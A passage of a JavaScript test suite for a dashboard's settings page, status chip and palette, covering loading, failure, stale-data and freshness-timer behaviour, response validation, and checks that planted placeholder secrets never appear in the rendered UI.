test('settings: loading, first failure, verified empty, cached failure, retry and elapsed freshness', async () => {
  const h = await harness()
  h.queries.settings = h.loading()
  assert.match(h.text(h.render('page')), /Settings: loading/)
  h.queries.settings = h.fail(undefined)
  h.queries.settings.error = new Error('private transport secret')
  assert.match(h.text(h.render('page')), /Settings: no verified data available/)
  assert.doesNotMatch(h.text(h.tree()), /private transport secret/)
  const data = structuredClone(settingsFixture)
  data.plugin.schema = {}; data.plugin.values = {}; data.plugin.sources = {}; data.loops = []
  h.queries.settings = h.good(data)
  assert.match(h.text(h.render('page')), /verified-empty Settings: backend read succeeded/)
  h.queries.settings = h.fail(structuredClone(settingsFixture))
  assert.match(h.text(h.render('page')), /Settings: showing last good data/)
  h.buttons(h.tree()).filter(button => button.props.children === 'Retry').at(-1).props.onClick()
  assert.equal(h.calls.at(-1), 'refetch')
  h.queries.settings = h.good(structuredClone(settingsFixture))
  h.render('page')
  h.advance(120000, -3600000)
  assert.match(h.text(h.tree()), /Settings: showing last good data/)
  h.queries.settings = h.good(structuredClone(settingsFixture))
  assert.match(h.text(h.render('page')), /Settings: backend read succeeded/)
  h.unmount()
  assert.equal(h.timerCount(), 0)
})

test('settings: malformed nested successes rejected before caching', async () => {
  const h = await harness()
  h.render('page')
  const mutations = [
    d => { d.plugin = null }, d => { d.plugin.seats.reviewer = null },
    d => { delete d.plugin.values.cap }, d => { d.plugin.sources.cap = 'guessed' },
    d => { d.plugin.schema.cap = null }, d => { d.plugin.values.cap = '4' },
    d => { d.loops[0].seats.reviewer.max_steps = -1 }, d => { d.loops[0].flags = [] },
    d => { delete d.loops[0].flags.fix_ci }, d => { d.loops[0].flags.cap = -1 },
    d => { delete d.loops[0].seats.reviewer }, d => { d.loops.push(d.loops[0]) },
    d => { d.loops[0].seats.reviewer = null }, d => { d.read_at = 'now' },
    d => { delete d.plugin.seats.reviewer.credential_kind },
    d => { d.plugin.seats.reviewer.app_id = 123 },
    d => { d.plugin.seats.reviewer.key_file = {} },
    d => { d.plugin.seats.reviewer.credential_kind = 'app' },
    d => { d.loops[0].seats.reviewer.credential_kind = 'guessed' },
    d => { d.loops[0].seats.reviewer.app_id = '123' },
    d => { d.loops[0].seats.reviewer.key_file = '/wrong-kind.pem' },
    d => { d.loops[0].seats.reviewer.extra = 'unvalidated' },
    ...[0, -1, '123', null, {}, true].map(appId => d => {
      Object.assign(d.loops[0].seats.reviewer, { credential_kind: 'app', app_id: appId, token_file: '', key_file: '/synthetic/review.pem' })
    }),
    d => { Object.assign(d.loops[0].seats.reviewer, { credential_kind: 'app', app_id: 123, key_file: '/synthetic/review.pem' }) },
    d => { Object.assign(d.loops[0].seats.reviewer, { credential_kind: 'app', app_id: 123, token_file: '', key_file: '' }) }
  ]
  for (const mutate of mutations) {
    const data = structuredClone(settingsFixture); mutate(data); h.respond(data)
    await assert.rejects(h.options.settings.queryFn(), error => error.code === 'INVALID_RESPONSE')
  }
  h.respond(structuredClone(settingsFixture))
  assert.equal((await h.options.settings.queryFn()).loops[0].id, 'alpha')
})

test('settings: secrets and invalid token paths withheld, token budgets and valid paths retained', async () => {
  const h = await harness()
  const data = structuredClone(settingsFixture)
  for (const [key, value] of Object.entries({ api_key: 'private-api-value', password: 'private-password', future_token_file: 'private-token-value', future_daily_tokens: '1250', safe_token_file: '~/credentials/seat.pat' })) {
    data.plugin.schema[key] = { label: key, description: '', type: 'str', default: value }
    data.plugin.values[key] = value; data.plugin.sources[key] = 'set'
  }
  data.loops[0].seats.reviewer.token_file = 'ghp_privatePAT'
  data.loops[0].reason = 'private-reason'
  h.queries.settings = h.good(data)
  const text = h.text(h.render('page'))
  assert.doesNotMatch(text, /private-api-value|private-password|private-token-value|ghp_privatePAT|private-reason/)
  assert.match(text, /1250/)
  assert.match(text, /~\/credentials\/seat.pat/)
  assert.match(text, /Invalid token path withheld/)
  assert.equal(h.buttons(h.tree()).some(button => /save|apply|merge/i.test(String(button.props.children))), false)
})

for (const [mode, fixture] of [['PAT', settingsFixture], ['mixed', settingsMixedFixture], ['App', settingsAppFixture]]) {
  test('settings: real backend ' + mode + ' fixture validates and renders typed credentials', async () => {
    const h = await harness()
    h.respond(structuredClone(fixture))
    h.render('page')
    h.queries.settings = h.good(await h.options.settings.queryFn())
    const text = h.text(h.render('page'))
    for (const seat of Object.values(fixture.loops[0].seats)) {
      assert.ok(text.includes('credential_kind ' + seat.credential_kind))
      if (seat.credential_kind === 'app') {
        assert.ok(text.includes('app_id ' + seat.app_id))
        assert.ok(text.includes('key_file ' + seat.key_file))
        assert.equal(seat.token_file, '')
      } else if (seat.token_file) assert.ok(text.includes(seat.token_file))
    }
    assert.doesNotMatch(text, /BEGIN.*PRIVATE KEY|installation.token|Sensitive value withheld/)
  })
}

test('settings: App key paths and dynamic schema are path-sensitive, not PEM or secret text', async () => {
  const h = await harness()
  const data = structuredClone(settingsFixture)
  for (const [key, value] of Object.entries({ future_app_key_file: 'private-key-content', future_key_file: '-----BEGIN PRIVATE KEY-----\nprivate-pem\n-----END PRIVATE KEY-----', safe_app_key_file: '~/credentials/reviewer.pem' })) {
    data.plugin.schema[key] = { label: key, description: '', type: 'str', default: value }
    data.plugin.values[key] = value; data.plugin.sources[key] = 'set'
  }
  Object.assign(data.loops[0].seats.reviewer, { credential_kind: 'app', app_id: 12345, key_file: '/synthetic/review.pem', token_file: '' })
  h.respond(data)
  h.render('page')
  h.queries.settings = h.good(await h.options.settings.queryFn())
  const text = h.text(h.render('page'))
  assert.match(text, /credential_kind app/)
  assert.match(text, /app_id 12345/)
  assert.match(text, /\/synthetic\/review.pem/)
  assert.match(text, /~\/credentials\/reviewer.pem/)
  assert.doesNotMatch(text, /private-key-content|private-pem|BEGIN PRIVATE KEY/)
  assert.match(text, /Invalid key path withheld/)
})

test('palette only: unseen successful cache read expires despite backward wall clock', async () => {
  const h = await harness()
  h.cacheRead()
  h.moveWall(-3600000)
  h.advance(60000, 0)
  assert.match(h.detail(), /^stale · idle/)
  h.advance(60000, -60000)
  assert.match(h.detail(), /^stale/)
  assert.equal(h.timerCount(), 0)
  assert.equal(h.calls.length, 0)
})

test('palette only: exact elapsed boundary, hung fetch/error events never extend freshness', async () => {
  const h = await harness()
  const row = h.cacheRead({ runs: [], counts: { running: 2 } })
  assert.match(h.detail(), /^verified · 2 running/)
  h.moveWall(-3600000)
  h.advance(59999, 0)
  row.state.fetchStatus = 'fetching'
  h.emit({ type: 'updated', action: { type: 'fetch' }, query: row })
  assert.match(h.detail(), /^verified · 2 running/)
  h.advance(1, 0)
  assert.match(h.detail(), /^stale · 2 running/)
  const stamp = row.state.dataUpdatedAt
  row.state.status = 'error'
  h.emit({ type: 'updated', action: { type: 'error' }, query: row })
  assert.match(h.detail(), /^stale/)
  row.state.status = 'success'
  h.emit({ type: 'observerResultsUpdated', query: row })
  assert.match(h.detail(), /^stale/)
  assert.equal(row.state.dataUpdatedAt, stamp)
  assert.equal(h.timerCount(), 0)
  assert.equal(h.calls.length, 0)
})

test('palette only: fresh timestamp resets shared-data expiry; identity resets same timestamp', async () => {
  const h = await harness()
  const row = h.cacheRead()
  const data = row.state.data
  h.advance(60000, -3600000)
  assert.match(h.detail(), /^stale/)
  h.cacheRead(data)
  assert.match(h.detail(), /^verified-empty/)
  h.advance(59999, 0)
  assert.match(h.detail(), /^verified-empty/)
  h.advance(1, 0)
  assert.match(h.detail(), /^stale/)
  h.cacheRead({ runs: [], counts: { pending: 1 } })
  assert.match(h.detail(), /^verified · 1 pending/)
  h.advance(60000, 0)
  assert.match(h.detail(), /^stale · 1 pending/)
  assert.equal(h.timerCount(), 0)
})

for (const cachedAge of [30000, 60000]) {
  test(`palette only: registration anchors preexisting ${cachedAge}ms cache without mounted hooks`, async () => {
    const h = await harness({ cachedAge })
    h.moveWall(-3600000)
    if (cachedAge === 30000) {
      h.advance(29999, 0)
      assert.match(h.detail(), /^verified-empty/)
      h.advance(1, 0)
    }
    assert.match(h.detail(), /^stale/)
    assert.equal(h.timerCount(), 0)
    assert.equal(h.listenerCount(), 1)
    h.dispose()
    assert.equal(h.listenerCount(), 0)
    assert.equal(h.calls.length, 0)
  })
}

test('palette only: forward-clock expiry stays stale after rollback', async () => {
  const h = await harness()
  h.cacheRead()
  h.moveWall(60000)
  assert.match(h.detail(), /^stale/)
  h.moveWall(-3600000)
  assert.match(h.detail(), /^stale/)
})

test('shared freshness: palette and chip agree on the overview read; queued old timer cannot expire newer read', async () => {
  const h = await harness()
  h.overviewRead()
  h.render('status')
  const oldCallbacks = h.pendingTimers()
  assert.equal(oldCallbacks.length, 1)
  h.advance(30000)
  const row = h.overviewRead(h.queries.overview.data)
  h.queries.overview = { ...h.queries.overview, ...row.state }
  h.render('status')
  oldCallbacks.forEach(fn => fn())
  assert.match(h.detail(), /^verified-empty/)
  assert.match(h.text(h.tree()), /verified-empty/)
  h.advance(60000, -3600000)
  assert.match(h.detail(), /^stale/)
  assert.match(h.text(h.tree()), /stale/)
  h.unmount()
  assert.equal(h.timerCount(), 0)
  assert.match(h.detail(), /^stale/)
  h.dispose()
  assert.equal(h.listenerCount(), 0)
})

for (const kind of ['now', 'stats']) {
  test(`page ${kind}: first load never claims empty or zero`, async () => {
    const h = await harness()
    h.queries[kind] = h.loading()
    const text = h.text(h.render('page'))
    assert.match(text, /loading/)
    assert.doesNotMatch(text, kind === 'now' ? /No active or recent failed/ : /No turns in this window|seat turns/)
  })
  test(`page ${kind}: initial failure is unavailable and retry executes`, async () => {
    const h = await harness()
    let retried = 0
    h.queries[kind] = { ...h.fail(undefined), refetch: () => retried++ }
    const tree = h.render('page')
    const text = h.text(tree)
    assert.match(text, /unavailable/)
    assert.match(text, /Backend read failed/)
    assert.doesNotMatch(text, /fixture backend offline/)
    assert.doesNotMatch(text, kind === 'now' ? /No active or recent failed/ : /No turns in this window|seat turns/)
    // Each section has its own callback; retrying one must not refetch the other. Verified
    // sections draw no Retry, so the failed section's is the only one on the page.
    const retries = h.buttons(tree).filter(n => h.text([n]) === 'Retry')
    assert.equal(retries.length, 1)
    retries[0].props.onClick()
    assert.equal(retried, 1)
  })
  test(`page ${kind}: cached failure keeps data and last good timestamp but not empty claim`, async () => {
    const h = await harness()
    h.queries[kind] = h.fail(h.queries[kind].data)
    const text = h.text(h.render('page'))
    assert.match(text, /stale/)
    assert.match(text, /showing last good data, not current status/)
    assert.match(text, /Last good read:/)
    assert.doesNotMatch(text, kind === 'now' ? /No active or recent failed/ : /No turns in this window/)
    if (kind === 'stats') assert.match(text, /seat turns/)
  })
  test(`page ${kind}: recovered successful empty is explicitly verified`, async () => {
    const h = await harness()
    h.queries[kind] = h.fail(undefined)
    h.render('page')
    h.queries[kind] = h.good(kind === 'now' ? { runs: [], counts: {} } : { turns: {} })
    const text = h.text(h.render('page'))
    assert.match(text, /verified-empty/)
    assert.doesNotMatch(text, /unavailable|fixture backend offline/)
    assert.match(text, kind === 'now' ? /No active or recent failed/ : /No turns in this window/)
  })
  test(`${kind}: expired cached read is stale without a fetch error`, async () => {
    const h = await harness()
    h.queries[kind].dataUpdatedAt -= 180000
    assert.match(h.text(h.render('page')), /stale/)
  })
  test(`${kind}: malformed successful response rejects instead of empty`, async () => {
    const h = await harness()
    h.render('page')
    h.respond({})
    await assert.rejects(h.options[kind].queryFn(), /Invalid/)
    h.respond(kind === 'now' ? { runs: [], counts: {}, available: true } : { turns: {} })
    await h.options[kind].queryFn()
    assert.match(h.calls.at(-1), /loop=fixture-loop/)
  })
}

test('real missing-ledger stats payload is unavailable, not malformed or verified zero', async () => {
  const h = await harness()
  h.render('page')
  h.respond(noLedgerStats)
  const data = await h.options.stats.queryFn()
  h.queries.stats = h.good(data)
  h.render('page')
  const section = () => h.flatten(h.tree()).find(n => n.type === 'section' &&
    n.children.some(c => c.type === 'h2' && h.text([c]) === 'Seat turns (7d)'))
  // Restrict assertions to stats: Right now may independently be verified-empty.
  const statsText = () => h.text([section()])
  assert.match(statsText(), /unavailable.*No run ledger available/)
  assert.doesNotMatch(statsText(), /verified-empty|No turns in this window|0 seat turns|could not be verified/)
  h.advance(120000)
  assert.match(statsText(), /unavailable.*No run ledger available/)
  h.queries.stats = { ...h.queries.stats, isError: true, error: new Error('offline') }
  h.render('page')
  assert.match(statsText(), /Backend read failed/)
  assert.doesNotMatch(statsText(), /0 seat turns|No turns in this window/)
  h.queries.stats = h.good({ turns: {} })
  h.render('page')
  assert.match(statsText(), /verified-empty.*0 seat turns.*No turns in this window/)
  assert.doesNotMatch(statsText(), /No run ledger available/)
})

test('Seat turns renders the same from the turns view as from the full report, every window (#3035)', async () => {
  const h = await harness()
  const section = () => h.flatten(h.tree()).find(n => n.type === 'section' &&
    n.children.some(c => c.type === 'h2' && /^Seat turns \(/.test(h.text([c]))))
  const shown = data => {
    h.queries.stats = h.good(data)
    h.render('page')
    return h.text([section()])
  }
  // Cards, then a seat row: seat, turns, ok, failed, waiting, other, retried, ran median/max, waited.
  const expected = {
    '24h': ['6 seat turns', '5.0 min median reviewer turn', 'reviewer 4 3 1 0 — 2 5.0 min 10.2 min 13 s'],
    '7d': ['10 seat turns', 'fixer 3 2 0 1 — 2 15.0 min 25.0 min 68 s'],
    '30d': ['14 seat turns', 'fixer 5 3 1 1 — 4 5.0 min 25.0 min 38 s'],
  }
  assert.deepEqual(Object.keys(turnsParity).sort(), ['24h', '30d', '7d'])
  for (const [since, { full, turns }] of Object.entries(turnsParity)) {
    const fromTurns = shown(turns)
    // Every character the section draws from the payload: the cards (total and per-seat
    // median) and the seat rows with their states, retries and duration summaries.
    assert.equal(fromTurns, shown(full), since)
    for (const piece of expected[since]) assert.ok(fromTurns.includes(piece), since + ': ' + fromTurns)
    assert.match(fromTurns, /median reviewer turn/)
  }
  // The windows really differ, so this is not one window's answer three times.
  assert.notEqual(shown(turnsParity['24h'].turns), shown(turnsParity['30d'].turns))
})

test('chip: loading, unavailable, cached failure, recovery, timestamps and retry', async () => {
  const h = await harness()
  h.queries.overview = h.loading()
  assert.match(h.text(h.render('status')), /loop: loading/)
  h.queries.overview = h.fail(undefined)
  let tree = h.render('status')
  assert.match(h.text(tree), /loop: unavailable/)
  h.buttons(tree).find(n => h.text([n]) === 'Retry').props.onClick()
  assert.ok(h.calls.includes('refetch'))
  h.queries.overview = h.fail(overview(overviewLoop('fixture-loop', { counts: { pending: 2, waiting: 3, uncertain: 4 } })))
  tree = h.render('status')
  assert.match(h.text(tree), /stale · 2 pending · 3 retry-waiting · 4 need you/)
  assert.match(h.buttons(tree)[0].props.title, /Last good read:.*Backend read failed/)
  assert.doesNotMatch(h.buttons(tree)[0].props.title, /fixture backend offline/)
  assert.equal(h.notices.length, 0)
  assert.equal(h.store.size, 0)
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop')))
  tree = h.render('status')
  assert.match(h.text(tree), /verified-empty · idle/)
  h.buttons(tree)[0].props.onClick()
  assert.deepEqual(h.navigations, ['/diaktoros?loop=fixture-loop'])
})

test('pending and retry-waiting are not idle or verified-empty in page and chip', async () => {
  const h = await harness()
  h.queries.now = h.good({ runs: [], counts: { pending: 2, waiting: 3 }, available: true })
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop', { counts: { pending: 2, waiting: 3 } })))
  for (const id of ['page', 'status']) {
    const text = h.text(h.render(id))
    assert.match(text, /2 pending · 3 retry-waiting/)
    assert.doesNotMatch(text, /No active or recent failed|idle/)
  }
})

test('loop discovery gates requests; failure and successful no-loops are distinct', async () => {
  const h = await harness()
  for (const id of ['page', 'status']) {
    h.queries.loops = h.loading()
    assert.match(h.text(h.render(id)), /loading/)
    assert.equal(h.options.now.enabled, false)
    h.queries.loops = h.fail(undefined)
    const tree = h.render(id)
    assert.match(h.text(tree), /unavailable/)
    assert.doesNotMatch(h.text(tree), /No loops configured|idle/)
    h.buttons(tree).find(n => h.text([n]) === 'Retry').props.onClick()
    h.queries.loops = h.good({ loops: [] })
    assert.match(h.text(h.render(id)), /verified-empty/)
    assert.equal(h.options.now.enabled, false)
  }
  // No selectable loop mounts no seat-turn section, so no stats observer exists at all (#3043).
  assert.equal(h.options.stats, undefined)
  h.respond({})
  await assert.rejects(h.options.loops.queryFn(), /Invalid loops/)
})

test('nonempty cached rows and stats remain visible after failed refresh', async () => {
  const h = await harness()
  h.queries.now = h.fail({ runs: [{ pr: 42, seat: 'reviewer', head: 'fixture', state: 'waiting', why: 'waiting to retry' }], counts: { waiting: 1 } })
  h.queries.stats = h.fail({ turns: { reviewer: { turns: 7, states: { waiting: 2 }, retried: 1 } } })
  const tree = h.render('page')
  assert.match(h.text(tree), /#42/)
  assert.match(h.text(tree), /7 seat turns/)
  assert.equal(h.flatten(tree).filter(n => n.type === 'div' && n.props.role === 'alert').length, 2)
})

test('cached loop discovery failure is visible in page and chip', async () => {
  const h = await harness()
  h.queries.loops = h.fail(h.queries.loops.data)
  for (const id of ['page', 'status']) assert.match(h.text(h.render(id)), /stale/)
  h.queries.overview = h.fail(undefined)
  assert.match(h.text(h.render('status')), /unavailable/)
  assert.doesNotMatch(h.text(h.render('status')), /idle/)
})

test('changing loop and window selects isolated query keys without ambiguous now calls', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'fixture second' }] })
  let tree = h.render('page')
  h.buttons(tree).find(n => h.text([n]) === 'fixture second').props.onClick()
  tree = h.render('page')
  assert.equal(h.options.now.queryKey[2], 'fixture second')
  assert.equal(h.options.stats.queryKey[2], 'fixture second')
  h.buttons(tree).find(n => h.text([n]) === '30d').props.onClick()
  h.render('page')
  assert.equal(h.options.stats.queryKey[3], '30d')
  h.respond({ runs: [], counts: {}, available: true })
  await h.options.now.queryFn()
  assert.equal(h.calls.at(-1), '/now?loop=fixture%20second')
})

test('last-good timestamp is retained through refresh failure, not replaced by error time', async () => {
  const h = await harness()
  const stamp = h.queries.now.dataUpdatedAt - 10000
  h.queries.now.dataUpdatedAt = stamp
  h.queries.overview.dataUpdatedAt = stamp
  const date = new Date(stamp).toLocaleString()
  assert.ok(h.text(h.render('page')).includes(date))
  h.queries.now.isError = true
  h.queries.now.error = new Error('fixture later failure')
  assert.ok(h.text(h.render('page')).includes(date))
  assert.ok(h.buttons(h.render('status'))[0].props.title.includes(date))
  h.queries.overview.isError = true
  h.queries.overview.error = new Error('fixture later failure')
  assert.ok(h.buttons(h.render('status'))[0].props.title.includes(date))
})

test('refresh keeps verified data and timestamp while in flight, with no flicker or Retry', async () => {
  const h = await harness()
  const quiet = h.text(h.render('page'))
  h.queries.now.isFetching = true
  const tree = h.render('page')
  assert.equal(h.text(tree), quiet)
  assert.doesNotMatch(h.text(tree), /refreshing|Reading…/)
  assert.equal(h.buttons(tree).filter(n => ['Retry', 'Reading…'].includes(h.text([n]))).length, 0)
  // A failed refresh does get the disclosure and a disabled Retry while it re-reads.
  h.queries.now = { ...h.queries.now, isError: true, error: new Error('offline'), isFetching: true }
  const failed = h.render('page')
  assert.match(h.text(failed), /showing last good data.*refreshing…/)
  assert.equal(h.buttons(failed).find(n => h.text([n]) === 'Reading…').props.disabled, true)
})

test('chip notifications only follow successful verified reads, keyed per loop', async () => {
  const h = await harness()
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop', { counts: { uncertain: 1 } })))
  h.render('status')
  assert.equal(h.notices.length, 0)
  assert.equal(h.store.get('needsYou:fixture-loop'), 1)
  h.queries.overview = h.fail(overview(overviewLoop('fixture-loop', { counts: { uncertain: 3 } })))
  h.render('status')
  // A failed read is not news and must not rebaseline the loop either.
  assert.equal(h.store.get('needsYou:fixture-loop'), 1)
  assert.equal(h.notices.length, 0)
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop', { counts: { uncertain: 3 } })))
  h.render('status')
  assert.equal(h.notices.length, 1)
  assert.match(h.notices[0].message, /3 run\(s\) need you \(fixture-loop\)/)
  assert.equal(h.store.get('needsYou:fixture-loop'), 3)
})

for (const id of ['page', 'status']) {
  test(`${id}: elapsed expiry is sticky when wall clock moves backwards`, async () => {
    const h = await harness()
    h.queries.now.isFetching = true
    h.render(id)
    h.moveWall(-3600000)
    h.advance(60000, 0)
    assert.match(h.text(h.tree()), /stale/)
    assert.doesNotMatch(h.text(h.tree()), /No active or recent failed/)
    if (id === 'status') assert.doesNotMatch(h.text(h.tree()), /verified/)
    h.advance(120000, 0)
    assert.doesNotMatch(h.text(h.tree()), /verified-empty|No turns in this window/)
    // Health legitimately owns one freshness wake-up; advance past its ten-minute read so
    // every mounted expiry timer has fired before asserting none were left behind.
    h.advance(600000, 0)
    assert.equal(h.timerCount(), 0)
    h.render(id)
    assert.doesNotMatch(h.text(h.tree()), /verified/)
    h.queries.now = h.good({ runs: [], counts: {}, available: true })
    h.queries.loops = h.good(h.queries.loops.data)
    h.queries.overview = h.good(h.queries.overview.data)
    h.queries.stats = h.good({ turns: {} })
    h.render(id)
    assert.match(h.text(h.tree()), /verified-empty/)
    h.advance(60000, -60000)
    assert.match(h.text(h.tree()), /stale/)
    h.unmount()
    assert.equal(h.timerCount(), 0)
  })
  test(`${id}: empty now expires at boundary while refresh hangs, without manual render`, async () => {
    const h = await harness()
    h.queries.now.isFetching = true
    h.render(id)
    assert.match(h.text(h.tree()), /verified-empty/)
    h.advance(59999)
    assert.doesNotMatch(h.text(h.tree()), /stale/)
    h.advance(1)
    assert.match(h.text(h.tree()), /stale/)
    assert.doesNotMatch(h.text(h.tree()), /No active or recent failed/)
    if (id === 'status') assert.doesNotMatch(h.text(h.tree()), /verified/)
    h.unmount()
    assert.equal(h.timerCount(), 0)
  })
  test(`${id}: verified-empty loop discovery expires with setup claim`, async () => {
    const h = await harness()
    h.queries.loops = h.good({ loops: [] })
    h.render(id)
    h.advance(120000)
    assert.match(h.text(h.tree()), /stale/)
    assert.doesNotMatch(h.text(h.tree()), /No loops configured|no loops configured|hermes dk setup/)
  })
}

test('page: stats empty claim expires without polling or manual render', async () => {
  const h = await harness()
  h.render('page')
  assert.match(h.text(h.tree()), /No turns in this window/)
  h.advance(120000)
  assert.doesNotMatch(h.text(h.tree()), /No turns in this window|verified-empty/)
})

test('expiry timer re-arms for a new successful timestamp and cleans up on failure', async () => {
  const h = await harness()
  h.render('status')
  h.advance(30000)
  h.queries.overview = h.good(overview(overviewLoop('fixture-loop')))
  h.render('status')
  assert.equal(h.timerCount(), 2)
  h.advance(30000)
  assert.match(h.text(h.tree()), /verified-empty/)
  h.advance(30000)
  assert.match(h.text(h.tree()), /stale/)
  h.queries.overview = h.fail(undefined)
  h.render('status')
  assert.equal(h.timerCount(), 1)
  h.unmount()
  assert.equal(h.timerCount(), 0)
})

test('sticky expiry resets on a timestamp-only success with structurally shared data', async () => {
  const h = await harness()
  h.render('status')
  const data = h.queries.overview.data
  h.advance(60000, -3600000)
  assert.match(h.text(h.tree()), /stale/)
  h.queries.overview = { ...h.queries.overview, isError: true, error: new Error('offline') }
  h.render('status')
  h.queries.overview = { ...h.queries.overview, isError: false }
  h.render('status')
  assert.match(h.text(h.tree()), /stale/)
  h.queries.overview = h.good(data)
  h.render('status')
  assert.match(h.text(h.tree()), /verified-empty/)
  h.advance(60000, 0)
  assert.match(h.text(h.tree()), /stale/)
  // A new identity at the same timestamp is a distinct successful read as well.
  h.queries.loops = h.good(h.queries.loops.data)
  h.queries.overview = { ...h.queries.overview, data: overview(overviewLoop('fixture-loop')) }
  h.render('status')
  assert.match(h.text(h.tree()), /verified-empty/)
  h.advance(60000, 0)
  assert.match(h.text(h.tree()), /stale/)
  h.unmount()
  assert.equal(h.timerCount(), 0)
})

test('nested now responses reject invalid counts, run rows and a ledger-absent payload with counts', async () => {
  const h = await harness()
  h.render('page')
  for (const value of [-1, Infinity, NaN, 1.5, '2', null]) {
    h.respond({ runs: [], counts: { running: value }, available: true })
    await assert.rejects(h.options.now.queryFn(), /Invalid now/)
  }
  const row = { pr: 42, seat: 'reviewer', head: 'abcdef0', state: 'waiting', why: 'waiting to retry' }
  for (const run of [null, {}, { ...row, pr: -1 }, { ...row, pr: 1.5 },
    { ...row, seat: null }, { ...row, head: {} }, { ...row, state: 'not-a-state' }, { ...row, why: {} }]) {
    h.respond({ runs: [run], counts: {}, available: true })
    await assert.rejects(h.options.now.queryFn(), /Invalid now/)
  }
  // A ledger that could not be read must not arrive with counts: that would be a manufactured zero.
  h.respond({ runs: [], counts: { uncertain: 1 }, available: false })
  await assert.rejects(h.options.now.queryFn(), /Invalid now/)
  h.respond({ runs: [], counts: {}, available: 'yes' })
  await assert.rejects(h.options.now.queryFn(), /Invalid now/)
  h.respond({ runs: [row], counts: { waiting: 1 }, available: true })
  await h.options.now.queryFn()
  for (const pacing of [{ seats: { reviewer: null } }, { seats: [] }, { holds: [null] }, { holds: {} }]) {
    h.respond({ runs: [], counts: {}, pacing, available: true })
    await assert.rejects(h.options.now.queryFn(), /Invalid now/)
  }
})

test('nested stats responses reject null seats and invalid numeric fields before caching', async () => {
  const h = await harness()
  h.render('page')
  const row = { turns: 2, retried: 1, states: { succeeded: 2 }, ran: { median: 1, max: 2 }, waited: null }
  for (const seat of [null, [], {}, { ...row, turns: -1 }, { ...row, retried: Infinity },
    { ...row, states: { failed: NaN } }, { ...row, ran: { median: -1 } }, { ...row, waited: [] }]) {
    h.respond({ turns: { reviewer: seat } })
    await assert.rejects(h.options.stats.queryFn(), /Invalid stats/)
  }
  h.respond({ turns: { reviewer: row } })
  await h.options.stats.queryFn()
})

test('arbitrary transport errors never appear in page, health, drawer, or chip tooltips', async () => {
  const h = await harness()
  const secret = '/home/private/tokens/pat?token=secret-token ' + 'X'.repeat(5000)
  for (const kind of ['loops', 'now', 'stats', 'health']) {
    h.queries[kind].isError = true
    h.queries[kind].error = new Error(secret)
  }
  h.queries.pr = { ...h.fail(undefined), error: new Error(secret) }
  for (const id of ['page', 'status']) {
    const tree = h.render(id)
    assert.doesNotMatch(h.text(tree), /secret-token|private\/tokens|XXXXX/)
    for (const node of h.flatten(tree)) {
      if (typeof node === 'object') assert.doesNotMatch(node.props.title || '', /secret-token|private\/tokens|XXXXX/)
    }
  }
  h.queries.now.data = { runs: [{ pr: 42, seat: 'reviewer', head: 'fixture', state: 'failed', why: 'failed: see explain' }], counts: { failed: 1 } }
  const tree = h.render('page')
  h.buttons(tree).find(n => h.text([n]).includes('#42')).props.onClick()
  assert.doesNotMatch(h.text(h.tree()), /secret-token|private\/tokens|XXXXX/)
  assert.match(h.text(h.tree()), /Backend read failed/)
})

test('invalid response category is bounded and does not reveal error message', async () => {
  const h = await harness()
  h.queries.now = { ...h.fail(undefined), error: { code: 'INVALID_RESPONSE', message: 'secret-token' } }
  assert.match(h.text(h.render('page')), /Backend response could not be verified/)
  assert.doesNotMatch(h.text(h.tree()), /secret-token/)
})

test('already stale empty loop cache never offers setup instruction', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [] })
  h.queries.loops.dataUpdatedAt -= 180000
  assert.match(h.text(h.render('page')), /stale/)
  assert.doesNotMatch(h.text(h.tree()), /No loops configured|hermes dk setup/)
})

test('RunRow retains responsive wrapping and full-width narrow reason', async () => {
  const h = await harness()
  h.queries.now = h.good({ runs: [{ pr: 42, seat: 'reviewer', head: 'abcdef0', state: 'waiting', why: 'long fixture reason' }], counts: { waiting: 1 } })
  const tree = h.render('page')
  const row = h.buttons(tree).find(node => h.text([node]).includes('#42'))
  assert.match(row.props.className, /flex-wrap/)
  const reason = h.flatten([row]).find(node => node.type === 'span' && node.props.children === 'long fixture reason')
  assert.match(reason.props.className, /basis-full.*break-words.*sm:basis-auto.*sm:flex-1.*sm:truncate/)
})

// ---- Desktop slice 2: multi-loop visibility -------------------------------------------------

const TWO_LOOPS = { loops: [{ id: 'widgets', repo: 'acme/widgets' }, { id: 'gadgets', repo: 'acme/gadgets' }] }

test('chip: aggregate across all loops, naming each and showing a per-loop read failure', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(
    overviewLoop('widgets', { counts: { uncertain: 2, running: 1 } }),
    overviewLoop('gadgets', { error: true })))
  const tree = h.render('status')
  assert.equal(h.text(tree), 'loops: verified · widgets 1 running · 2 need you · gadgets read failed')
  assert.match(h.buttons(tree)[0].props.title, /Diaktoros · widgets, gadgets/)
})

// #701: a loop whose config file did not load is named by /loops and /overview, and reads as
// "config unreadable" (fix the file), never as "not read" (wait or retry) and never absent.
const UNREADABLE = { id: 'typo', repo: '', unreadable: true, reason: 'bad json' }
const unreadableOverview = id => ({ id, repo: '', available: false, error: true, unreadable: true,
  reason: 'bad json', counts: {}, needs_you: 0 })

test('chip: an unreadable loop is named as config unreadable beside the loop that loads', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id: 'widgets', repo: 'acme/widgets' }, UNREADABLE] })
  h.queries.overview = h.good(overview(overviewLoop('widgets', { counts: { running: 1 } }), unreadableOverview('typo')))
  const text = h.text(h.render('status'))
  assert.equal(text, 'loops: verified · widgets 1 running · typo config unreadable')
  assert.doesNotMatch(text, /not read/)
})

test('chip: an unreadable loop is named even when the overview read omits it', async () => {
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id: 'widgets', repo: 'acme/widgets' }, UNREADABLE] })
  h.queries.overview = h.good(overview(overviewLoop('widgets')))
  const text = h.text(h.render('status'))
  assert.match(text, /typo config unreadable/)
})

test('chip: a configured loop the overview did not name still reads not read', async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queries.overview = h.good(overview(overviewLoop('widgets')))
  assert.match(h.text(h.render('status')), /gadgets not read/)
})

test('page: an unreadable loop is listed with its reason, is not selectable, and the other loop still shows', async () => {
  const h = await harness()
